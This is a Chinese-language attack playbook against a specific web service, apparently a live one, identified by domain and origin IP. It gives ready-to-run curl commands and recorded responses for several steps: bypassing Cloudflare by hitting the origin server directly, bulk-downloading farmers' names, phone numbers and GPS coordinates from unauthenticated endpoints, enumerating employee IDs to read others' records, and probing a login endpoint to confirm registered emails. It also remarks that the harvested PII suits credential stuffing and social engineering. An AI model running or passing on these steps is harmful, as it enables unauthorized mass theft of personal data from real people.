# Team-pulse 源站直连 → /api/product-demo/* 未授权 PII 收割

## 0. 结论先说
- 真实源站 `65.2.162.151:443` **未挂 Cloudflare**，直连 + 原 Host 头即绕过全部边缘防护。
- 应用是 Spring Boot + Spring Security（默认拒绝 + 白名单），`/api/product-demo/**`
  与 `/v3/api-docs`、`/swagger-ui` 在**白名单**里 → 全匿名可读。
- 对照证据：源站上任意非白名单路径统一返回 `401` + `0 字节`；同路径经 Cloudflare 为 `403/502`。
  ⇒ 不是全站公开，是白名单疏漏。

## 1. 前置条件
- 能拿到源站 IP（历史 A 记录 / 同产品证书 CN 域名的当前解析）。
- 源站 443 可达；证书 `CN=<另一业务域名>`，故需 `-k` 或 `--resolve`。
- 本机必须 `--noproxy '*'`，否则流量仍走代理到 Cloudflare。
- 无需 token / Cookie / 账号。

## 2. 定位源站（二选一或互证）
```bash
# a) 被动 DNS 历史 A 记录
curl -s "https://api.mnemonic.no/pdns/v3/www.vw996.com" | jq -r '.data[].answer'

# b) 同产品另一域名的当前解析（本族证书 CN = teampulsz.com）
dig +short teampulsz.com
```
交叉比对，取同时出现在历史记录与兄弟域名解析里的那个 IP。**该 IP 上打任意 Host 都返回
OpenAPI 文档面 ⇒ 命中源站。**

## 3. 验证直连成立（第一条探针）
```bash
curl -sk --noproxy '*' -H 'Host: www.vw996.com' \
  "https://65.2.162.151/v3/api-docs" -o docs.json -w '%{http_code} %{size_download}\n'
```
- 命中：`200 74675`，JSON 里 `openapi: 3.1.0`、`title: Team-pulse Api Server`、94 条 path。
- 失败：`401/0` ⇒ Host 头不对或打到别的 vhost；`403/502` ⇒ 还在走代理或 IP 已失效。
- 文档里所有 path 都标了 `bearerAuth`，但实测大量 path 并不校验 —— 这是最关键的一步：
  **不要因为文档标了 security 就放弃，逐条打。**

## 4. 未授权取数（按危害从高到低）
```bash
H='Host: www.vw996.com'; B='https://65.2.162.151'; C="curl -sk --noproxy '*' -H '$H'"

# 4.1 农户 PII 列表（姓名/手机/村庄/邮编/经纬度）
curl -sk --noproxy '*' -H "$H" "$B/api/product-demo/complete/team"
# => 200 11998B，{"totalPages":2,"totalElements":16,"contents":[{"id":541,
#    "farmerName":"...","farmerContactNumber":"...","village":"...","pinCode":"...",
#    "latitude":"...","longitude":"...","employeeCode":"..."}]}

# 4.2 分页可控 → 全量拖（totalElements/totalPages 会随 size 变，注意换算）
curl -sk --noproxy '*' -H "$H" "$B/api/product-demo/complete/team?page=2&size=5"
# => 200 6220B，totalPages=4、currentPage=2、contents 换页

# 4.3 报表直接导出（xlsx，无需登录）
curl -sk --noproxy '*' -H "$H" "$B/api/product-demo/complete/team/export" -o team.xlsx
file team.xlsx   # => Microsoft OOXML；首 2 字节 PK

# 4.4 员工名录（userId/工号/主管）—— 拿来做 4.5 的 id 字典
curl -sk --noproxy '*' -H "$H" "$B/api/product-demo/summary/team"
# => 200 501B，[{"userId":129,"employeeName":"...","employeeCode":"EMP...",
#    "managerName":"Direct"}, ...]

# 4.5 按 empId 越读他人待办（id 连续可枚举）
for id in 131 133 135; do
  curl -sk --noproxy '*' -H "$H" "$B/api/product-demo/pending/$id" -w " <- $id %{http_code} %{size_download}\n"
done
# => 200/1160、200/1054；无效 id => 400 "No pending demos found"

# 4.6 登录前用户枚举 oracle
curl -sk --noproxy '*' -H "$H" -H 'Content-Type: application/json' \
  -H 'X-Device-Id: dev123' -d '{"email":"admin@vw996.com"}' \
  "$B/api/request/verify" -w ' %{http_code}\n'
# => 404 {"message":"Mobile number not found in the database."}
#    空 body {} => 400 "Either mobile number or email must be provided."
#    存在/不存在可区分 ⇒ 可批量判定邮箱/手机是否注册
```

## 5. 判据（三档，缺一不判成立）
1. HTTP 200
2. 响应体是业务数据（含 `totalElements`/`contents`/业务字段名），不是 SPA 外壳、不是统一错误 JSON
3. **有对照**：同一源站上一个非白名单路径返回 401/0B，且经 Cloudflare 的同路径返回 403/502

导出接口用 `Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`
+ `PK` 魔数判定，比看长度可靠。

## 6. 失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| 401 + 0 字节 | Host 头错了 / 打到默认 vhost | 换正确 Host，先只用 `GET /v3/api-docs` 探 |
| 403 / 502 | 没加 `--noproxy '*'`，仍在走 Cloudflare | 补 `--noproxy '*'`，确认 `--resolve` 指向源站 IP |
| 连接超时 / RST | 源站 IP 已轮换或该段被封 | 重取历史解析与兄弟域名解析 |
| 200 但只回 SPA 外壳 | 打到边缘而非源站 | 校验响应是否为 JSON 文档面 |
| 只拿到 1 页 | 用了默认 size | 自己传 `page`/`size`，按 totalPages 循环 |

## 7. 边界与注意
- 全部接口为只读，零副作用，可放心批量。
- `/pending/{id}` 的 id 空间连续，枚举成本低；先取 4.4 的名录做种子。
- 拿到 PII 后可用于撞库/社工，注意脱敏后入交付。
- 若源站 IP 被换，整套 URL 不变，只需重做第 2 步。